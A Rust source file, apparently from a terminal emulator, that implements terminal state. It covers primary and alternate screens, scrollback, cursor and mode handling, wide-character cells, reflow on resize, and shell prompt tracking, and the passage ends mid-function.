//! Terminal state: the primary and alternate screens, scrollback, cursor,
//! modes, and the escape-sequence semantics (xterm-compatible subset).
//!
//! Zenkaku: a two-column character occupies a `WIDE` cell followed by a
//! `SPACER` cell. Overwriting either half clears the other, and a wide
//! character that does not fit at the right margin wraps (leaving a
//! padding spacer that reflow knows to drop).

use std::collections::{HashMap, VecDeque};
use std::sync::Arc;

use zenteru_text::cwidth::char_width;

use crate::base64;
use crate::cell::{flags, Attrs, Cell, Cells, Color, Row};
use crate::parser::{MAX_PARAMS, Params, Parser, Perform};

#[derive(Clone, Copy, PartialEq, Eq, Debug, Default)]
pub enum MouseMode {
    #[default]
    Off,
    /// 9 / 1000: presses (and releases for 1000).
    Click,
    /// 1002: + motion while a button is held.
    Drag,
    /// 1003: + all motion.
    Motion,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Modes {
    pub app_cursor: bool,
    pub app_keypad: bool,
    pub autowrap: bool,
    pub origin: bool,
    pub insert: bool,
    pub newline: bool,
    pub cursor_visible: bool,
    pub cursor_blink: bool,
    pub reverse_video: bool,
    pub bracketed_paste: bool,
    pub focus_events: bool,
    pub mouse: MouseMode,
    pub mouse_sgr: bool,
    pub alt_scroll: bool,
    pub sync_output: bool,
    /// DECSCUSR: 0/1 blinking block, 2 block, 3/4 underline, 5/6 bar.
    pub cursor_style: u8,
}

impl Default for Modes {
    fn default() -> Self {
        Self {
            app_cursor: false,
            app_keypad: false,
            autowrap: true,
            origin: false,
            insert: false,
            newline: false,
            cursor_visible: true,
            cursor_blink: true,
            reverse_video: false,
            bracketed_paste: false,
            focus_events: false,
            mouse: MouseMode::Off,
            mouse_sgr: false,
            alt_scroll: true,
            sync_output: false,
            cursor_style: 0,
        }
    }
}

#[derive(Clone, Copy, PartialEq, Eq, Debug, Default)]
enum Charset {
    #[default]
    Ascii,
    DecGraphics,
}

#[derive(Clone, Debug, Default)]
pub struct Cursor {
    pub x: usize,
    pub y: usize,
    pub attrs: Attrs,
    pub pending_wrap: bool,
}

#[derive(Clone, Debug, Default)]
struct Saved {
    cursor: Cursor,
    origin: bool,
    charsets: [Charset; 2],
    gl: usize,
}

/// How many alternate screens can be set aside at once (a full-screen
/// program inside another inside another…).
const MAX_ALT_DEPTH: usize = 8;

/// An outer program's alternate screen, set aside while a program it
/// started has the alternate screen (see `Terminal::enter_alt`).
#[derive(Clone, Debug)]
struct AltFrame {
    rows: Vec<Row>,
    /// Columns of the screen when it was set aside.
    cols: usize,
    cursor: Cursor,
    saved: Saved,
    /// Scroll region (top, bottom).
    region: (usize, usize),
}

fn fingerprint(rows: &[Row]) -> u64 {
    use std::hash::{Hash, Hasher};
    let mut h = std::collections::hash_map::DefaultHasher::new();
    rows.hash(&mut h);
    h.finish()
}

#[derive(Clone, Copy, PartialEq, Eq, Debug, Default)]
pub enum PromptPhase {
    #[default]
    Unknown,
    /// Prompt drawn, user editing the command line (after OSC 133;B).
    Editing,
    /// Command running (after OSC 133;C).
    Running,
    /// Command finished (after OSC 133;D).
    Finished,
}

#[derive(Clone, Debug, Default)]
pub struct PromptState {
    pub phase: PromptPhase,
    /// Where the command line input starts (absolute line, column).
    pub input_start: Option<(u64, usize)>,
    pub command: Option<String>,
    pub exit_status: Option<i32>,
    pub cwd: Option<String>,
    /// OSC 633;E arrived for the command about to run.
    command_fresh: bool,
    /// The user entered a line at the shell waiting here (`line_entered`)
    /// and no command has started since: the next one is theirs.
    entered: bool,
    /// Absolute lines where prompts started, for ⌘↑ / ⌘↓.
    pub marks: Vec<u64>,
}

#[derive(Clone, Debug, PartialEq)]
pub enum Event {
    Title(String),
    Bell,
    Clipboard(String),
    Cwd(String),
    Prompt(PromptPhase),
    UserVar(String, String),
    Notify(String, String),
    /// Decoded JSON payload of `OSC 1337 ; ZenteruCompletions=…`.
    Completions(String),
    /// A command the user entered has started: the first OSC 133;C after
    /// `Terminal::line_entered`, with its command line. Prompt marks are
    /// only output, and any program can print them with a command line of
    /// its choosing; this is the one that belongs in the session's history.
    Ran(String),
}

pub struct Terminal {
    pub cols: usize,
    pub rows: usize,
    primary: Vec<Row>,
    alt: Vec<Row>,
    alt_active: bool,
    /// Alternate screens of outer programs, innermost last.
    alt_stack: Vec<AltFrame>,
    /// Fingerprint of the alternate screen as it was last handed back to an
    /// outer program; still matching means nothing was drawn since.
    alt_restored: Option<u64>,
    /// The alternate screen was entered with a cursor save (1049).
    alt_saved_cursor: bool,
    pub scrollback: VecDeque<Row>,
    pub scrollback_limit: usize,
    /// Lines dropped off the top of scrollback, ever. Absolute line `n` is
    /// `scrollback[n - dropped]` or the screen below it.
    pub dropped: u64,
    pub cursor: Cursor,
    saved: [Saved; 2],
    top: usize,
    bottom: usize,
    tabs: Vec<bool>,
    pub modes: Modes,
    charsets: [Charset; 2],
    gl: usize,
    pub title: String,
    title_stack: Vec<String>,
    responses: Vec<u8>,
    events: Vec<Event>,
    /// Rows scrolled back from the bottom in the view.
    pub display_offset: usize,
    /// Hyperlink targets (OSC 8): a cell's `link` is an index here, plus 1.
    links: Vec<Arc<str>>,
    /// The id each target has, so the same one is not stored twice.
    link_ids: HashMap<Arc<str>, u16>,
    parser: Option<Parser>,
    last_char: Option<char>,
    rng: u64,
    pub prompt: PromptState,
    /// OSC 4 / 10 / 11 / 12 overrides.
    pub palette: [Option<(u8, u8, u8)>; 256],
    pub fg_override: Option<(u8, u8, u8)>,
    pub bg_override: Option<(u8, u8, u8)>,
    pub cursor_color: Option<(u8, u8, u8)>,
    /// Cell size in pixels, for `CSI 14 t` / `16 t`.
    pub cell_px: (u16, u16),
    pub user_vars: Vec<(String, String)>,
    /// Bumped on every change that affects rendering.
    pub generation: u64,
    /// Absolute line where the screen started after the last `clear`
    /// (ED 2 / ED 3). Resizing never pulls lines above it back on screen.
    pub screen_floor: Option<u64>,
    /// ED 3 erased the scrollback and nothing has been printed since.
    scrollback_just_erased: bool,
    /// OSC 1337 RemoteHost named another machine: its CurrentDir is not ours.
    remote_host: bool,
}

const DEFAULT_SCROLLBACK: usize = 10_000;

/// Capability names answered per XTGETTCAP request; the rest are dropped.
const MAX_TCAP_NAMES: usize = 64;

/// Hyperlink targets (OSC 8) held at once; a cell names its target by a
/// 16-bit id, and 0 is "no link".
const MAX_LINKS: usize = u16::MAX as usize - 1;

/// Longest hyperlink target taken (bytes); what browsers accept.
const MAX_LINK_LEN: usize = 2083;

/// Replies held for the pty between two reads of them (bytes). A program
/// asks a handful of questions at a time; past this they go unanswered.
const MAX_REPLIES: usize = 64 * 1024;

/// Longest command line recorded or looked for (cells on screen, or
/// characters of an OSC 633;E).
const MAX_COMMAND: usize = 16 * 1024;

/// Events held for the app between two reads of the queue.
const MAX_EVENTS: usize = 1024;

/// Of which prompt-phase events: a shell goes through three per command.
const MAX_PROMPT_EVENTS: usize = 16;

/// Longest working directory (bytes) taken from OSC 7 or CurrentDir.
const MAX_CWD: usize = 4096;

/// User variables (OSC 1337 SetUserVar) held per session, and the longest
/// name and value (bytes) taken.
const MAX_USER_VARS: usize = 256;
const MAX_VAR_NAME: usize = 128;
const MAX_VAR_VALUE: usize = 16 * 1024;

/// Longest notification title and body (characters) taken from OSC 9 / 777.
const MAX_NOTIFY_TITLE: usize = 128;
const MAX_NOTIFY_BODY: usize = 512;

impl Terminal {
    pub fn new(cols: usize, rows: usize) -> Self {
        Self::seeded(cols, rows, crate::lineref::seed())
    }

    /// `new` with the state of the line-id salt generator given.
    fn seeded(cols: usize, rows: usize, rng: u64) -> Self {
        let cols = cols.max(2);
        let rows = rows.max(1);
        let a = Attrs::default();
        Self {
            cols,
            rows,
            primary: (0..rows).map(|_| Row::new(cols, &a)).collect(),
            alt: (0..rows).map(|_| Row::new(cols, &a)).collect(),
            alt_active: false,
            alt_stack: Vec::new(),
            alt_restored: None,
            alt_saved_cursor: false,
            scrollback: VecDeque::new(),
            scrollback_limit: DEFAULT_SCROLLBACK,
            dropped: 0,
            cursor: Cursor::default(),
            saved: Default::default(),
            top: 0,
            bottom: rows - 1,
            tabs: (0..cols).map(|i| i % 8 == 0).collect(),
            modes: Modes::default(),
            charsets: Default::default(),
            gl: 0,
            title: String::new(),
            title_stack: Vec::new(),
            responses: Vec::new(),
            events: Vec::new(),
            display_offset: 0,
            links: Vec::new(),
            link_ids: HashMap::new(),
            parser: Some(Parser::new()),
            last_char: None,
            rng,
            prompt: PromptState::default(),
            palette: [None; 256],
            fg_override: None,
            bg_override: None,
            cursor_color: None,
            cell_px: (8, 16),
            user_vars: Vec::new(),
            generation: 0,
            screen_floor: None,
            scrollback_just_erased: false,
            remote_host: false,
        }
    }

    // ---- public API ------------------------------------------------------

    pub fn feed(&mut self, bytes: &[u8]) {
        let mut p = self.parser.take().unwrap_or_default();
        p.advance(self, bytes);
        self.parser = Some(p);
        self.generation = self.generation.wrapping_add(1);
    }

    pub fn take_responses(&mut self) -> Vec<u8> {
        std::mem::take(&mut self.responses)
    }

    pub fn take_events(&mut self) -> Vec<Event> {
        std::mem::take(&mut self.events)
    }

    /// The user (or a plugin for them) sent a line to the shell that is
    /// waiting at its prompt in this terminal: the command that starts
    /// next is reported as `Event::Ran`.
    pub fn line_entered(&mut self) {
        self.prompt.entered = true;
    }

    pub fn alt_screen(&self) -> bool {
        self.alt_active
    }

    pub fn screen(&self) -> &[Row] {
        if self.alt_active { &self.alt } else { &self.primary }
    }

    fn grid(&mut self) -> &mut Vec<Row> {
        if self.alt_active { &mut self.alt } else { &mut self.primary }
    }

    pub fn link(&self, id: u16) -> Option<&str> {
        id.checked_sub(1).and_then(|i| self.links.get(i as usize)).map(|l| &**l)
    }

    /// Absolute index of the first screen row.
    pub fn screen_base(&self) -> u64 {
        self.dropped + self.scrollback.len() as u64
    }

    /// Total lines (scrollback + screen), as absolute end.
    pub fn abs_end(&self) -> u64 {
        self.screen_base() + self.rows as u64
    }

    /// The row at absolute line `abs`, if still held.
    pub fn line(&self, abs: u64) -> Option<&Row> {
        let rel = abs.checked_sub(self.dropped)? as usize;
        if rel < self.scrollback.len() {
            self.scrollback.get(rel)
        } else {
            self.screen().get(rel - self.scrollback.len())
        }
    }

    /// The row at absolute line `abs`, for rewriting in place (marks the
    /// terminal changed).
    pub fn line_mut(&mut self, abs: u64) -> Option<&mut Row> {
        let rel = abs.checked_sub(self.dropped)? as usize;
        self.generation = self.generation.wrapping_add(1);
        let sb = self.scrollback.len();
        if rel < sb { self.scrollback.get_mut(rel) } else { self.grid().get_mut(rel - sb) }
    }

    /// The row shown at view row `y`, accounting for `display_offset`.
    pub fn view_row(&self, y: usize) -> Option<&Row> {
        let base = self.screen_base() - self.display_offset as u64;
        self.line(base + y as u64)
    }

    /// Absolute line shown at view row `y`.
    pub fn view_abs(&self, y: usize) -> u64 {
        self.screen_base() - self.display_offset as u64 + y as u64
    }

    pub fn scroll_view(&mut self, delta: isize) {
        let max = if self.alt_active { 0 } else { self.scrollback.len() };
        let off = (self.display_offset as isize + delta).clamp(0, max as isize);
        if off as usize != self.display_offset {
            self.display_offset = off as usize;
            self.generation += 1;
        }
    }

    pub fn scroll_to_bottom(&mut self) {
        if self.display_offset != 0 {
            self.display_offset = 0;
            self.generation += 1;
        }
    }

    /// Text between two absolute positions (inclusive start, exclusive end
    /// column), joining soft-wrapped rows without newlines.
    pub fn text_range(&self, start: (u64, usize), end: (u64, usize)) -> String {
        let mut out = String::new();
        if end < start {
            return out;
        }
        for abs in start.0..=end.0 {
            let Some(row) = self.line(abs) else { continue };
            let from = if abs == start.0 { start.1 } else { 0 };
            let to = if abs == end.0 { end.1.min(self.cols) } else { self.cols };
            let stored = to.min(row.cells.len());
            let mut s = String::new();
            for c in row.cells.get(from..stored).unwrap_or(&[]) {
                if !c.is_spacer() {
                    c.push_text(&mut s);
                }
            }
            if abs != end.0 && !row.wrapped {
                s.truncate(s.trim_end_matches(' ').len());
                out.push_str(&s);
                out.push('\n');
            } else {
                // The columns the row does not store are blanks.
                out.push_str(&s);
                out.extend(std::iter::repeat_n(' ', to.saturating_sub(from.max(stored))));
            }
        }
        out
    }

    /// Absolute position of the cursor.
    pub fn cursor_abs(&self) -> (u64, usize) {
        (self.screen_base() + self.cursor.y as u64, self.cursor.x)
    }

    /// The command line being edited: text from the OSC 133;B mark (or the
    /// start of the cursor's logical line) to the end of that logical line,
    /// plus the cursor's grapheme index in it. Its ends are looked for
    /// within a long command line's rows of the cursor: marks and wrapping
    /// come from the output, which can put the mark anywhere and wrap the
    /// whole scrollback into one line.
    pub fn edit_line(&self) -> (String, usize) {
        self.edit_span(self.command_rows(), true).map(|span| self.edit_line_in(span)).unwrap_or_default()
    }

    /// `edit_line`, or `None` when the rows the line runs over hold more
    /// than `max_cells` cells. For callers that ask after every burst of
    /// output: megabytes printed without a line break are one logical line
    /// under the cursor, no command line, and gathering them takes tens of
    /// milliseconds.
    pub fn edit_line_up_to(&self, max_cells: usize) -> Option<(String, usize)> {
        self.edit_span((max_cells / self.cols) as u64, false).map(|span| self.edit_line_in(span))
    }

    /// Where the line being edited starts, and the row it ends on. Past
    /// `max_rows` rows from the cursor an end is no longer looked for: the
    /// line is `cut` there, or else there is none.
    fn edit_span(&self, max_rows: u64, cut: bool) -> Option<((u64, usize), u64)> {
        let (cy, cx) = self.cursor_abs();
        let start = match self.prompt.input_start {
            Some(s) if self.prompt.phase == PromptPhase::Editing && s <= (cy, cx) && !(cut && cy - s.0 > max_rows) => s,
            _ => {
                let mut l = cy;
                while l > self.dropped && !(cut && cy - l >= max_rows) && self.line(l - 1).is_some_and(|r| r.wrapped) {
                    l -= 1;
                    if !cut && cy - l >= max_rows {
                        return None;
                    }
                }
                (l, 0)
            }
        };
        let mut end_line = cy;
        while !(cut && end_line - cy >= max_rows) && self.line(end_line).is_some_and(|r| r.wrapped) {
            end_line += 1;
        }
        if !cut && end_line - start.0 >= max_rows {
            return None;
        }
        Some((start, end_line))
    }

    /// The text of the rows from `start` to the end of row `end_line`, and
    /// the cursor's grapheme index in it.
    fn edit_line_in(&self, (start, end_line): ((u64, usize), u64)) -> (String, usize) {
        let before = self.text_range(start, self.cursor_abs());
        let mut all = self.text_range(start, (end_line, self.cols));
        all.truncate(all.trim_end_matches(' ').len());
        let cursor = zenteru_text::text::grapheme_count(&before);
        (all, cursor)
    }

    /// The text of `edit_line` without the cursor's place in it: counting
    /// graphemes up to the cursor is most of what `edit_line` costs, and
    /// who only reads the line (the remembered-password check, on every
    /// change of the screen) has no use for it.
    pub fn edit_text(&self) -> String {
        self.edit_span(self.command_rows(), true).map(|span| self.edit_text_in(span)).unwrap_or_default()
    }

    /// `edit_text`, or `None` when the rows the line runs over hold more
    /// than `max_cells` cells (as `edit_line_up_to`).
    pub fn edit_text_up_to(&self, max_cells: usize) -> Option<String> {
        self.edit_span((max_cells / self.cols) as u64, false).map(|span| self.edit_text_in(span))
    }

    fn edit_text_in(&self, (start, end_line): ((u64, usize), u64)) -> String {
        let mut all = self.text_range(start, (end_line, self.cols));
        all.truncate(all.trim_end_matches(' ').len());
        all
    }

    /// Put the terminal back into shape after a panic in the middle of
    /// changing it (`session::contained`): as many rows as the screen
    /// has, none wider than it, cursor and margins inside it, and a parser
    /// that starts afresh. What was on screen stays where it can.
    pub fn recover(&mut self) {
        let (cols, rows) = (self.cols, self.rows);
        for grid in [&mut self.primary, &mut self.alt] {
            grid.truncate(rows);
            grid.resize(rows, Row::new(cols, &Attrs::default()));
            grid.iter_mut().for_each(|r| r.resize(cols));
        }
        self.scrollback.iter_mut().for_each(|r| r.resize(cols));
        self.alt_stack.clear();
        self.cursor.x = self.cursor.x.min(cols - 1);
        self.cursor.y = self.cursor.y.min(rows - 1);
        self.cursor.pending_wrap = false;
        self.top = 0;
        self.bottom = rows - 1;
        self.tabs = (0..cols).map(|i| i % 8 == 0).collect();
        self.display_offset = self.display_offset.min(self.scrollback.len());
        self.parser = Some(Parser::new());
        self.responses.clear();
        self.generation = self.generation.wrapping_add(1);
    }

    /// Rows a command line of `MAX_COMMAND` cells takes at this width.
    fn command_rows(&self) -> u64 {
        (MAX_COMMAND / self.cols).max(1) as u64
    }

    pub fn resize(&mut self, cols: usize, rows: usize) {
        let cols = cols.max(2);
        let rows = rows.max(1);
        if cols == self.cols && rows == self.rows {
            return;
        }
        // Primary screen reflows; the alternate screen is cropped / padded.
        let (pcx, pcy) = if self.alt_active {
            (self.saved[0].cursor.x, self.saved[0].cursor.y)
        } else {
            (self.cursor.x, self.cursor.y)
        };
        let mut lines: Vec<Row> = self.scrollback.drain(..).collect();
        let sb_len = lines.len();
        lines.append(&mut self.primary);
        let dropped_before = self.dropped;
        let floor_row = self.screen_floor.and_then(|f| f.checked_sub(dropped_before)).map(|f| f as usize).filter(|&f| f <= sb_len + pcy);
        let (mut new_lines, (nx, ny), new_floor) = reflow(lines, (pcx, sb_len + pcy), self.cols, cols, floor_row);
        // Split into scrollback + screen with the cursor on screen.
        let total = new_lines.len();
        let mut start = total.saturating_sub(rows);
        // Don't pull lines from before a `clear` back onto the screen.
        if let Some(fl) = new_floor {
            start = start.max(fl);
        }
        if ny < start {
            start = ny;
        }
        new_lines.truncate((start + rows).max(ny + 1).min(total));
        let screen: Vec<Row> = new_lines.split_off(start);
        for r in &mut new_lines {
            r.cells.shrink_to_fit();
        }
        self.scrollback = new_lines.into();
        self.primary = screen;
        while self.primary.len() < rows {
            self.primary.push(Row::new(cols, &Attrs::default()));
        }
        for r in &mut self.primary {
            r.resize(cols);
        }
        self.screen_floor = new_floor.map(|fl| dropped_before + fl as u64).filter(|_| floor_row.is_some());
        let new_cursor = (nx.min(cols - 1), ny - start);
        if self.alt_active {
            self.saved[0].cursor.x = new_cursor.0;
            self.saved[0].cursor.y = new_cursor.1.min(rows - 1);
            self.alt.truncate(rows);
            while self.alt.len() < rows {
                self.alt.push(Row::new(cols, &Attrs::default()));
            }
            for r in &mut self.alt {
                r.resize(cols);
                r.wrapped = false;
            }
            self.cursor.x = self.cursor.x.min(cols - 1);
            self.cursor.y = self.cursor.y.min(rows - 1);
        } else {
            self.cursor.x = new_cursor.0;
            self.cursor.y = new_cursor.1.min(rows - 1);
            // Keep the alt screen sized too.
            self.alt = (0..rows).map(|_| Row::new(cols, &Attrs::default())).collect();
        }
        self.cursor.pending_wrap = false;
        // Prompt marks on reflowed lines are approximate; drop the input start.
        self.prompt.input_start = None;
        self.cols = cols;
        self.rows = rows;
        self.top = 0;
        self.bottom = rows - 1;
        self.tabs = (0..cols).map(|i| i % 8 == 0).collect();
        self.trim_scrollback();
        self.display_offset = self.display_offset.min(self.scrollback.len());
        self.generation += 1;
    }

    // ---- internals -------------------------------------------------------


    fn trim_scrollback(&mut self) {
        while self.scrollback.len() > self.scrollback_limit {
            self.scrollback.pop_front();
            self.dropped += 1;
        }
    }

    fn erase_attrs(&self) -> Attrs {
        Attrs { bg: self.cursor.attrs.bg, ..Attrs::default() }
    }

    /// Blank the rows `from..to` of the screen in place.
    fn clear_rows(&mut self, from: usize, to: usize) {
        let (cols, a) = (self.cols, self.erase_attrs());
        for row in &mut self.grid()[from..to] {
            row.clear(cols, &a);
        }
    }

    /// Scroll lines `top..=bottom` up by `n`. No row is allocated or
    /// freed for the screen: the rows that leave are blanked and come back
    /// in at the bottom.
    fn scroll_up(&mut self, n: usize) {
        let (top, bottom) = (self.top, self.bottom);
        let n = n.min(bottom - top + 1);
        if !self.alt_active && top == 0 {
            for row in &mut self.primary[..n] {
                self.scrollback.push_back(history_row(row));
                if self.display_offset > 0 {
                    // Keep the viewed content in place while scrolled back.
                    self.display_offset += 1;
                }
            }
            self.trim_scrollback();
            self.display_offset = self.display_offset.min(self.scrollback.len());
        }
        self.clear_rows(top, top + n);
        self.grid()[top..=bottom].rotate_left(n);
    }

    fn scroll_down(&mut self, n: usize) {
        let (top, bottom) = (self.top, self.bottom);
        let n = n.min(bottom - top + 1);
        self.clear_rows(bottom + 1 - n, bottom + 1);
        self.grid()[top..=bottom].rotate_right(n);
    }

    fn linefeed(&mut self) {
        self.cursor.pending_wrap = false;
        if self.cursor.y == self.bottom {
            self.scroll_up(1);
        } else if self.cursor.y + 1 < self.rows {
            self.cursor.y += 1;
        }
    }

    fn reverse_index(&mut self) {
        self.cursor.pending_wrap = false;
        if self.cursor.y == self.top {
            self.scroll_down(1);
        } else if self.cursor.y > 0 {
            self.cursor.y -= 1;
        }
    }

    /// Clear the other half of any zenkaku character overlapping `x`.
    fn unsplit(&mut self, y: usize, x: usize) {
        let (cols, a) = (self.cols, self.erase_attrs());
        unsplit_in(&mut self.grid()[y], x, cols, &a);
    }

    /// Cells are about to be inserted or removed at column `x`: a zenkaku
    /// character lying across that boundary is cut in two, so both of its
    /// halves go. One that starts at `x` is left whole and moves with the
    /// rest of the line.
    fn split_wide(&mut self, y: usize, x: usize) {
        let a = self.erase_attrs();
        let row = &mut self.grid()[y];
        // (A spacer whose left neighbour is not wide is wrap padding: the
        // cell before it belongs to another character.)
        if x > 0 && x < row.cells.len() && row.cells[x].is_spacer() && row.cells[x - 1].is_wide() {
            row.cells[x - 1] = Cell::blank(&a);
            row.cells[x] = Cell::blank(&a);
        }
    }

    fn print_char(&mut self, c: char) {
        let c = if self.charsets[self.gl] == Charset::DecGraphics { dec_graphics(c) } else { c };
        let w = char_width(c);
        if w == 0 {
            self.combine(c);
            return;
        }
        self.scrollback_just_erased = false;
        let cols = self.cols;
        if self.cursor.pending_wrap && self.modes.autowrap {
            let y = self.cursor.y;
            self.grid()[y].wrapped = true;
            self.cursor.x = 0;
            self.linefeed();
        }
        self.cursor.pending_wrap = false;
        if w == 2 && self.cursor.x == cols - 1 {
            if self.modes.autowrap {
                let (x, y) = (self.cursor.x, self.cursor.y);
                self.unsplit(y, x);
                let mut pad = Cell::blank(&self.erase_attrs());
                pad.flags = flags::SPACER;
                self.grid()[y].cells[x] = pad;
                self.grid()[y].wrapped = true;
                self.cursor.x = 0;
                self.linefeed();
            } else {
                return;
            }
        }
        let (x, y) = (self.cursor.x, self.cursor.y);
        if self.modes.insert {
            self.split_wide(y, x);
            let a = self.erase_attrs();
            let row = &mut self.grid()[y];
            // Past the end of the row there is nothing to push right.
            if x < row.cells.len() {
                for _ in 0..w {
                    row.cells.insert(x, Cell::blank(&a));
                }
                row.cells.truncate(cols);
                if row.cells.len() == cols && row.cells[cols - 1].is_wide() {
                    row.cells[cols - 1] = Cell::blank(&a);
                }
            }
        }
        let at = self.cursor.attrs;
        let erase = self.erase_attrs();
        let mut cell = Cell { c, extra: None, fg: at.fg, bg: at.bg, ul: at.ul, flags: at.flags, link: at.link };
        let row = if self.alt_active { &mut self.alt[y] } else { &mut self.primary[y] };
        let end = row.cells.len();
        if x < end {
            unsplit_in(row, x, cols, &erase);
            if w == 2 {
                unsplit_in(row, x + 1, cols, &erase);
            }
        }
        if w == 2 {
            cell.flags |= flags::WIDE;
            let mut sp = cell.clone();
            sp.c = ' ';
            sp.flags = (sp.flags & !flags::WIDE) | flags::SPACER;
            if x >= end {
                // At or past the end of the row, as most text is written.
                row.cells.pad_to(x);
                row.cells.push(cell);
                row.cells.push(sp);
            } else {
                row.cells[x + 1] = sp;
                row.cells[x] = cell;
            }
        } else if x >= end {
            row.cells.pad_to(x);
            row.cells.push(cell);
        } else {
            row.cells[x] = cell;
        }
        if row.id == 0 {
            row.id = crate::lineref::uuid7(&mut self.rng);
        }
        self.last_char = Some(c);
        if x + w >= cols {
            self.cursor.x = cols - 1;
            self.cursor.pending_wrap = true;
        } else {
            self.cursor.x = x + w;
        }
    }

    /// A run of printable ASCII, as `print_char` would write it a
    /// character at a time: each stretch that fits on the row is written
    /// in one go.
    fn print_run(&mut self, mut run: &[u8]) {
        // Insert mode and the line-drawing set take the long way.
        if self.modes.insert || self.charsets[self.gl] != Charset::Ascii {
            for &b in run {
                self.print_char(b as char);
            }
            return;
        }
        self.scrollback_just_erased = false;
        let cols = self.cols;
        let at = self.cursor.attrs;
        let cell = |b: u8| Cell { c: b as char, extra: None, fg: at.fg, bg: at.bg, ul: at.ul, flags: at.flags, link: at.link };
        while !run.is_empty() {
            if self.cursor.pending_wrap && self.modes.autowrap {
                let y = self.cursor.y;
                self.grid()[y].wrapped = true;
                self.cursor.x = 0;
                self.linefeed();
            }
            self.cursor.pending_wrap = false;
            let (x, y) = (self.cursor.x, self.cursor.y);
            let n = run.len().min(cols - x);
            let (now, rest) = run.split_at(n);
            run = rest;
            let row = if self.alt_active { &mut self.alt[y] } else { &mut self.primary[y] };
            let end = row.cells.len();
            // The cells written over, if the row reaches that far.
            let over = x.min(end)..(x + n).min(end);
            if row.cells[over.clone()].iter().any(|c| c.flags & (flags::WIDE | flags::SPACER) != 0) {
                // Half a zenkaku character is in the way: its other half
                // has to go too, which `print_char` sees to.
                for &b in now {
                    self.print_char(b as char);
                }
                continue;
            }
            row.cells.pad_to(x);
            let (onto, after) = now.split_at(over.len());
            for (c, &b) in row.cells[over].iter_mut().zip(onto) {
                *c = cell(b);
            }
            row.cells.extend(after.iter().map(|&b| cell(b)));
            if row.id == 0 {
                row.id = crate::lineref::uuid7(&mut self.rng);
            }
            self.last_char = Some(now[n - 1] as char);
            if x + n >= cols {
                self.cursor.x = cols - 1;
                self.cursor.pending_wrap = true;
            } else {
                self.cursor.x = x + n;
            }
        }
    }

    /// Attach a zero-width code point to the previous cell.
    fn combine(&mut self, c: char) {
        let (mut x, y) = (self.cursor.x, self.cursor.y);
        if !self.cursor.pending_wrap {
            if x == 0 {
                return;
            }
            x -= 1;
        }
        let row = &mut self.grid()[y];
        if row.cells[x].is_spacer() && x > 0 {
            x -= 1;
        }
        row.cells[x].append(c);
    }

    fn set_x(&mut self, x: usize) {
        self.cursor.x = x.min(self.cols - 1);
        self.cursor.pending_wrap = false;
    }

    fn set_y(&mut self, y: usize) {
        let (lo, hi) = if self.modes.origin { (self.top, self.bottom) } else { (0, self.rows - 1) };
        self.cursor.y = (y + if self.modes.origin { self.top } else { 0 }).clamp(lo, hi);
        self.cursor.pending_wrap = false;
    }

    /// CUU / CUD: the cursor stops at the margin it is moving towards, and
    /// at the edge of the screen once it is already past that margin.
    fn move_rel(&mut self, dy: isize) {
        let y = self.cursor.y;
        let lo = if y >= self.top { self.top } else { 0 };
        let hi = if y <= self.bottom { self.bottom } else { self.rows - 1 };
        self.cursor.y = (y as isize + dy).clamp(lo as isize, hi as isize) as usize;
        self.cursor.pending_wrap = false;
    }

    fn erase_cells(&mut self, y: usize, from: usize, to: usize) {
        let a = self.erase_attrs();
        let to = to.min(self.cols);
        if from >= to {
            return;
        }
        self.unsplit(y, from);
        if to > 0 {
            self.unsplit(y, to - 1);
        }
        let blank = Cell::blank(&a);
        let row = &mut self.grid()[y];
        if blank.is_default() && to >= row.cells.len() {
            // Blank to the end of what the row holds: the row ends here.
            row.cells.truncate(from);
            return;
        }
        row.cells.pad_to(from);
        let stored = to.min(row.cells.len());
        row.cells[from..stored].fill(blank.clone());
        if stored < to {
            row.cells.resize(to, blank);
        }
    }

    fn erase_display(&mut self, mode: u16) {
        let (x, y) = (self.cursor.x, self.cursor.y);
        match mode {
            0 => {
                self.erase_cells(y, x, self.cols);
                self.grid()[y].wrapped = false;
                self.clear_rows(y + 1, self.rows);
            }
            1 => {
                self.clear_rows(0, y);
                self.erase_cells(y, 0, x + 1);
            }
            2 => {
                // Like most terminals, push a non-empty primary screen into
                // scrollback instead of losing it. Not when the scrollback
                // itself was erased just before: that is `clear` (E3, home,
                // ED 2 on macOS) or ⌘K followed by the shell's Ctrl+L, and
                // everything is meant to go.
                if !self.alt_active {
                    let used = self.primary.iter().rposition(|r| r.used() > 0).filter(|_| !self.scrollback_just_erased);
                    if let Some(last) = used {
                        // What was on screen ends here: don't let reflow join
                        // it to whatever is printed after the clear.
                        self.primary[last].wrapped = false;
                        for row in &mut self.primary[..=last] {
                            self.scrollback.push_back(history_row(row));
                        }
                        self.trim_scrollback();
                    }
                    self.screen_floor = Some(self.screen_base());
                }
                self.clear_rows(0, self.rows);
            }
            3 => {
                self.dropped += self.scrollback.len() as u64;
                self.scrollback.clear();
                if !self.alt_active {
                    self.screen_floor = Some(self.screen_base());
                }
                self.display_offset = 0;
                self.prompt.marks.clear();
                self.scrollback_just_erased = true;
            }
            _ => {}
        }
    }

    fn erase_line(&mut self, mode: u16) {
        let (x, y) = (self.cursor.x, self.cursor.y);
        match mode {
            0 => {
                self.erase_cells(y, x, self.cols);
                self.grid()[y].wrapped = false;
            }
            1 => self.erase_cells(y, 0, x + 1),
            2 => {
                self.erase_cells(y, 0, self.cols);
                self.grid()[y].wrapped = false;
            }
            _ => {}
        }
    }

    fn insert_lines(&mut self, n: usize) {
        let y = self.cursor.y;
        if y < self.top || y > self.bottom {
            return;
        }
        let bottom = self.bottom;
        let n = n.min(bottom - y + 1);
        self.clear_rows(bottom + 1 - n, bottom + 1);
        self.grid()[y..=bottom].rotate_right(n);
        self.cursor.x = 0;
        self.cursor.pending_wrap = false;
    }

    fn delete_lines(&mut self, n: usize) {
        let y = self.cursor.y;
        if y < self.top || y > self.bottom {
            return;
        }
        let bottom = self.bottom;
        let n = n.min(bottom - y + 1);
        self.clear_rows(y, y + n);
        self.grid()[y..=bottom].rotate_left(n);
        self.cursor.x = 0;
        self.cursor.pending_wrap = false;
    }

    fn insert_chars(&mut self, n: usize) {
        let (x, y) = (self.cursor.x, self.cursor.y);
        let a = self.erase_attrs();
        self.split_wide(y, x);
        let cols = self.cols;
        let row = &mut self.grid()[y];
        let n = n.min(cols - x);
        let blank = Cell::blank(&a);
        if x < row.cells.len() {
            row.cells.splice(x..x, std::iter::repeat_n(blank.clone(), n));
            row.cells.truncate(cols);
            if row.cells.len() == cols && row.cells[cols - 1].is_wide() {
